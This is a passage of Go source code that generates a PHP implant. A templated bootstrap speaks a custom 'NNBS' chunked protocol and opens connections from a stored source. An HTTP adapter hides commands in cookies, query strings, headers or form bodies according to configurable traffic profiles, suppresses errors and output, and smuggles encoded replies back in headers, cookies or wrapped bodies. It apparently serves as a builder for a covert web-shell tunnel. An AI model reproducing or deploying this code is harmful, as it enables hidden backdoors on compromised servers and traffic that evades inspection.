        if (!$accept($cfg, $req['nc'])) return null;
        if ($boot === null) { $st = $read($cfg, 'boot', $f); if ($f && strlen($st) === 8) $boot = $st; else { $boot = $rand(8); $write($cfg, 'boot', $boot, 0); } }
        return $pack($cfg, $req['md'], 0x31, $req, "NNBS\x05\x04" . chr($cfg['cp']) . "\x00" . pack('NN', 0, 262144) . $boot);
    }
    if (!$accept($cfg, $req['nc'])) return null;
    $p = $req['pl'];
    if (strlen($p) < 6 || substr($p, 0, 5) !== "NNBS\x05") return $err($cfg, $req, 'chunk_invalid');
    $op = ord($p[5]);
//@@NN_ANY_BEGIN
    if (%NN_CHUNK_OP_COND%) {
        if ($conn === null) {
            $f = false; $src = $read($cfg, 'source', $f);
            if ($f && is_string($src)) {
                $m = $cfg['rs'] ? 'process_mem' : ($cfg['mm'] !== '' ? $cfg['mm'] : 'ephemeral');
                try { $conn = $connFn($cfg, $src, $m); } catch (Throwable $e) { $del($cfg, 'source'); $conn = null; } catch (Exception $e) { $del($cfg, 'source'); $conn = null; }
            }
        }
        if ($conn === null) {
            $f = false;
            if ($boot === null) { $st = $read($cfg, 'boot', $f); if ($f && strlen($st) === 8) $boot = $st; else { $boot = $rand(8); $write($cfg, 'boot', $boot, 0); } }
            return $pack($cfg, $req['md'], 0x31, $req, "NNBS\x05\x04" . chr($cfg['cp']) . "\x00" . pack('NN', 0, 262144) . $boot);
        }
        %NN_CHUNK_OP_RETURN%
    }
//@@NN_END
    if (strlen($p) < 56) return $err($cfg, $req, 'chunk_invalid');
    if ($op === 1) { $f = $nn['stageChunk']; return $f($cfg, $req, $p); }
    if ($op === 2) { $f = $nn['stageInline']; return $f($cfg, $req, $p, $isBody); }
    return $err($cfg, $req, 'chunk_invalid');
};
`

func phpBootstrapFor(needReqChunk, needRespPull bool) string {
	source := renderBootstrapTemplate(phpBootstrapBase, needReqChunk, needRespPull)
	if needReqChunk || needRespPull {
		condition := "$op === 3 || $op === 4"
		result := "if ($op === 4) { $f = $nn['pullResp']; return $f($cfg, $req, $p); }\n$f = $nn['frameChunk']; return $f($cfg, $req, $p, $conn);"
		if needReqChunk && !needRespPull {
			condition = "$op === 3"
			result = "$f = $nn['frameChunk']; return $f($cfg, $req, $p, $conn);"
		} else if !needReqChunk && needRespPull {
			condition = "$op === 4"
			result = "$f = $nn['pullResp']; return $f($cfg, $req, $p);"
		}
		source = strings.Replace(source, "%NN_CHUNK_OP_COND%", condition, 1)
		source = strings.Replace(source, "%NN_CHUNK_OP_RETURN%", result, 1)
	}
	return source
}

func phpHTTPAdapter(tp traffic.TrafficProfile) string {
	var out strings.Builder
	reqCT := canonicalMediaType(tp.Request.ContentType)
	staticHeaders := phpStaticHeaderRules(tp)
	genericRules := len(tp.Request.Match) > 0 && !staticHeaders
	needRawCT := reqCT != ""
	for _, rule := range tp.Request.Match {
		if strings.ToLower(strings.TrimSpace(rule.Location)) == "content_type" {
			needRawCT = true
		}
	}
	out.WriteString(`$S = $_SERVER;
$gate = strcasecmp(isset($S['REQUEST_METHOD']) ? $S['REQUEST_METHOD'] : 'GET', $cfg['me']) === 0;
`)
	if needRawCT {
		out.WriteString("$rawCT = isset($S['CONTENT_TYPE']) ? $S['CONTENT_TYPE'] : '';\n")
	}
	if reqCT != "" {
		out.WriteString(`if ($gate) {
    $parts = explode(';', $rawCT, 2);
    $gate = strtolower(trim($parts[0])) === $cfg['ct'];
}
`)
	}
	if staticHeaders {
		for _, rule := range tp.Request.Match {
			fmt.Fprintf(&out, "if ($gate) $gate = %s;\n", phpHeaderRuleCondition(rule))
		}
	}
	if genericRules {
		out.WriteString(`$matchValue = function ($actual, $op, $exp) {
if ($op === 'exists') return is_string($actual) && $actual !== '';
if (!is_string($actual)) return false;
if ($op === 'exact') return $actual === $exp;
if ($op === 'prefix') return $exp === '' || strpos($actual, $exp) === 0;
if ($op === 'contains') return $exp === '' || strpos($actual, $exp) !== false;
return false;
};
`)
	}
	needPairs := tp.Request.Carrier.Type == traffic.CarrierCookie || tp.Request.Carrier.Type == traffic.CarrierQuery
	if genericRules {
		for _, location := range phpMatchLocations(tp) {
			if location == "query" || location == "cookie" {
				needPairs = true
			}
		}
	}
	if needPairs {
		out.WriteString(`$pairs = function ($raw, $sep) {
$res = array();
foreach (explode($sep, (string) $raw) as $part) {
$pos = strpos($part, '=');
$k = urldecode($pos === false ? $part : substr($part, 0, $pos));
if ($k !== '') $res[$k] = urldecode($pos === false ? '' : substr($part, $pos + 1));
}
return $res;
};
`)
	}
	needHeader := tp.Request.Carrier.Type == traffic.CarrierHeader && !phpInlineHeaderName(tp.Request.Carrier.FieldName)
	if genericRules {
		for _, rule := range tp.Request.Match {
			if strings.ToLower(strings.TrimSpace(rule.Location)) == "header" {
				needHeader = true
			}
		}
	}
	if needHeader {
		out.WriteString(`$header = function ($name) {
$k = 'HTTP_' . strtoupper(str_replace('-', '_', $name));
if (isset($S[$k])) return (string) $S[$k];
return strtolower($name) === 'content-type' && isset($S['CONTENT_TYPE']) ? (string) $S['CONTENT_TYPE'] : '';
};
`)
	}
	if genericRules {
		out.WriteString(`if ($gate) foreach ($cfg['ma'] as $rule) {
    $actual = '';
`)
		for _, location := range phpMatchLocations(tp) {
			fmt.Fprintf(&out, "if ($rule[0] === '%s') $actual = ", location)
			switch location {
			case "header":
				out.WriteString("$header($rule[1]);\n")
			case "query":
				out.WriteString("isset($pairs(isset($S['QUERY_STRING']) ? $S['QUERY_STRING'] : '', '&')[$rule[1]]) ? $pairs($S['QUERY_STRING'], '&')[$rule[1]] : '';\n")
			case "cookie":
				out.WriteString("isset($pairs(isset($S['HTTP_COOKIE']) ? str_replace('; ', '&', $S['HTTP_COOKIE']) : '', '&')[$rule[1]]) ? $pairs(str_replace('; ', '&', $S['HTTP_COOKIE']), '&')[$rule[1]] : '';\n")
			case "content_type":
				out.WriteString("$rawCT;\n")
			case "path":
				out.WriteString("isset($S['REQUEST_URI']) ? parse_url($S['REQUEST_URI'], PHP_URL_PATH) : '/';\n")
			}
		}
		out.WriteString("if (!$matchValue($actual, $rule[2], $rule[3])) { $gate = false; break; }\n}\n")
	}
	out.WriteString("$carrier = null;\n")
	body := traffic.IsBodyCarrier(tp.Request.Carrier.Type)
	fmt.Fprintf(&out, "$isBody = %s;\n", boolLiteral(body))
	if body && tp.Request.Carrier.Type != traffic.CarrierMultipartField && tp.Request.Carrier.Type != traffic.CarrierFormField {
		out.WriteString(`$body = '';
$cl = isset($S['CONTENT_LENGTH']) ? trim((string) $S['CONTENT_LENGTH']) : '';
if ($gate && ($cl === '' || (is_numeric($cl) && (int) $cl <= $cfg['mr']))) {
    $st = @fopen('php://input', 'rb');
    if (is_resource($st)) {
        while (!feof($st)) {
            $chunk = fread($st, 8192);
            if ($chunk === false) { $body = null; break; }
            if ($chunk === '') break;
            $body .= $chunk;
            if (strlen($body) > $cfg['mr']) { $body = null; break; }
        }
        fclose($st);
    }
}
`)
	}
	switch tp.Request.Carrier.Type {
	case traffic.CarrierRawBody:
		out.WriteString("$carrier = $body;\n")
	case traffic.CarrierTemplate:
		out.WriteString(`if (is_string($body)) {
    $s = 0;
    if ($cfg['le'] !== '') {
        $p = strpos($body, $cfg['le']);
        if ($p !== false) $s = $p + strlen($cfg['le']);
        else $body = null;
    }
    if (is_string($body)) {
        $e = $cfg['ri'] === '' ? strlen($body) : strpos($body, $cfg['ri'], $s);
        if ($e !== false) $carrier = substr($body, $s, $e - $s);
    }
}
`)
	case traffic.CarrierFormField:
		out.WriteString("if ($gate && isset($_POST[$cfg['fi']]) && is_string($_POST[$cfg['fi']]) && (!isset($S['CONTENT_LENGTH']) || trim((string) $S['CONTENT_LENGTH']) === '' || (is_numeric($S['CONTENT_LENGTH']) && (int) $S['CONTENT_LENGTH'] <= $cfg['mr']))) $carrier = $_POST[$cfg['fi']];\n")
	case traffic.CarrierMultipartField:
		out.WriteString(`$f = $cfg['fi'];
if ($gate && isset($_FILES[$f]['tmp_name']) && (!isset($_FILES[$f]['error']) || (int) $_FILES[$f]['error'] === UPLOAD_ERR_OK)) $carrier = @file_get_contents($_FILES[$f]['tmp_name']);
elseif ($gate && isset($_POST[$f]) && is_string($_POST[$f])) $carrier = $_POST[$f];
`)
	case traffic.CarrierHeader:
		if phpInlineHeaderName(tp.Request.Carrier.FieldName) {
			fmt.Fprintf(&out, "if ($gate) $carrier = %s;\n", phpServerHeaderExpr(tp.Request.Carrier.FieldName))
		} else {
			out.WriteString("if ($gate) $carrier = $header($cfg['fi']);\n")
		}
	case traffic.CarrierCookie:
		out.WriteString("if ($gate) { $cp = $pairs(isset($S['HTTP_COOKIE']) ? str_replace('; ', '&', $S['HTTP_COOKIE']) : '', '&'); if (isset($cp[$cfg['fi']])) $carrier = $cp[$cfg['fi']]; }\n")
	case traffic.CarrierQuery:
		out.WriteString("if ($gate) { $qp = $pairs(isset($S['QUERY_STRING']) ? $S['QUERY_STRING'] : '', '&'); if (isset($qp[$cfg['fi']])) $carrier = $qp[$cfg['fi']]; }\n")
	}
	out.WriteString("if ($gate && is_string($carrier) && strlen($carrier) <= $cfg['mr']) {\n")
	switch tp.Request.Encoding {
	case traffic.EncodingRaw:
		out.WriteString("$wire = $carrier;\n")
	case traffic.EncodingHex:
		out.WriteString("$carrier = trim($carrier);\n$wire = strlen($carrier) % 2 === 0 && preg_match('/^[0-9a-fA-F]+$/', $carrier) ? pack('H*', $carrier) : null;\n")
	case traffic.EncodingBase64, traffic.EncodingBase64URL:
		out.WriteString("$carrier = trim($carrier);\n")
		if tp.Request.Encoding == traffic.EncodingBase64URL {
			out.WriteString("$carrier = strtr($carrier, '-_', '+/');\n$carrier .= str_repeat('=', (4 - strlen($carrier) % 4) % 4);\n")
		}
		out.WriteString("$wire = base64_decode($carrier, true);\n")
	}
	out.WriteString(`if (is_string($wire) && strlen($wire) >= 76 && strlen($wire) <= 1048652) {
    $lvl = ob_get_level();
    ob_start();
    set_error_handler(function () { return true; });
    try { $init = $nn['init']; $init($cfg); $reqFn = $nn['request']; $out = $reqFn($cfg, $wire, $isBody); }
    catch (Throwable $e) { $out = null; }
    catch (Exception $e) { $out = null; }
    restore_error_handler();
    while (ob_get_level() > $lvl && @ob_end_clean()) {}
    if (is_string($out)) {
        @ini_set('display_errors', '0');
        @ini_set('zlib.output_compression', '0');
        while (ob_get_level() > 0 && @ob_end_clean()) {}
`)
	phpEncExpr := "$out"
	switch tp.Response.Encoding {
	case traffic.EncodingRaw:
		phpEncExpr = "$out"
	case traffic.EncodingHex:
		phpEncExpr = "bin2hex($out)"
	case traffic.EncodingBase64:
		phpEncExpr = "base64_encode($out)"
	case traffic.EncodingBase64URL:
		phpEncExpr = "rtrim(strtr(base64_encode($out), '+/', '-_'), '=')"
	}
	if tp.Response.Carrier.Type == traffic.CarrierHeader || tp.Response.Carrier.Type == traffic.CarrierCookie {
		stashThreshold := 4096
		switch tp.Response.Encoding {
		case traffic.EncodingHex:
			stashThreshold = 2048
		case traffic.EncodingBase64, traffic.EncodingBase64URL:
			stashThreshold = 3072
		}
		fmt.Fprintf(&out, "if (strlen($out) > %d && ($cfg['cp'] & 3) !== 0) { $stash = $nn['stashResp']; $stashed = $stash($cfg, $out); if (is_string($stashed)) $out = $stashed; }\n", stashThreshold)
		fmt.Fprintf(&out, "$enc = %s;\n", phpEncExpr)
		out.WriteString("if (strlen($enc) > 4096) { header('HTTP/1.1 500 Internal Server Error', true, 500); exit; }\n")
	} else {
		fmt.Fprintf(&out, "$enc = %s;\n", phpEncExpr)
	}
	out.WriteString(`if (function_exists('http_response_code')) http_response_code($cfg['st']);
else header('HTTP/1.1 ' . $cfg['st'], true, $cfg['st']);
`)
	if !hasCacheControlHeader(tp.Response.Headers) {
		out.WriteString("header('Cache-Control: no-store');\n")
	}
	if len(tp.Response.Headers) > 0 {
		out.WriteString("foreach ($cfg['hd'] as $h) header($h[0] . ': ' . $h[1]);\n")
	}
	if tp.Response.ContentType != "" {
		fmt.Fprintf(&out, "header('Content-Type: ' . %s);\n", QuotePHPString(tp.Response.ContentType))
	}
	out.WriteString("$rb = '';\n")
	switch tp.Response.Carrier.Type {
	case traffic.CarrierRawBody:
		out.WriteString("$rb = $enc;\n")
	case traffic.CarrierTemplate:
		out.WriteString("$rb = $cfg['px'] . $enc . $cfg['sx'];\n")
	case traffic.CarrierHeader:
		fmt.Fprintf(&out, "header(%s . ': ' . $enc);\n", QuotePHPString(tp.Response.Carrier.FieldName))
	case traffic.CarrierCookie:
		fmt.Fprintf(&out, "header('Set-Cookie: ' . %s . '=' . $enc . '; Path=/; HttpOnly', false);\n", QuotePHPString(tp.Response.Carrier.FieldName))
	}
	out.WriteString("header('Content-Length: ' . strlen($rb));\necho $rb;\nexit;\n}\n}\n}\n")
	return out.String()
}

func phpInlineHeaderName(name string) bool {
	return !strings.EqualFold(strings.TrimSpace(name), "content-type")
}

func phpStaticHeaderRules(tp traffic.TrafficProfile) bool {
	if len(tp.Request.Match) == 0 {
		return false
	}
	for _, rule := range tp.Request.Match {
		if strings.ToLower(strings.TrimSpace(rule.Location)) != "header" || !phpInlineHeaderName(rule.Name) {
			return false
		}
	}
	return true
}

func phpServerHeaderExpr(name string) string {
	key := QuotePHPString("HTTP_" + strings.ToUpper(strings.ReplaceAll(strings.TrimSpace(name), "-", "_")))
	return "(isset($S[" + key + "])?(string)$S[" + key + "]:'')"
}

func phpHeaderRuleCondition(rule traffic.MatchRule) string {
	value := phpServerHeaderExpr(rule.Name)
	switch strings.ToLower(strings.TrimSpace(rule.Op)) {
	case "exists":
		return value + "!==''"
	case "exact":
		return value + "===" + QuotePHPString(rule.Value)
	case "prefix":
		if rule.Value == "" {
			return "true"
		}
		return "strpos(" + value + "," + QuotePHPString(rule.Value) + ")===0"
	case "contains":
		if rule.Value == "" {
			return "true"
		}
		return "strpos(" + value + "," + QuotePHPString(rule.Value) + ")!==false"
	}
	return "false"
}

func phpMatchLocations(tp traffic.TrafficProfile) []string {
	seen := make(map[string]bool)
	var locations []string
	for _, rule := range tp.Request.Match {
		location := strings.ToLower(strings.TrimSpace(rule.Location))
		if !seen[location] {
			seen[location] = true
			locations = append(locations, location)
		}
	}
	return locations
}
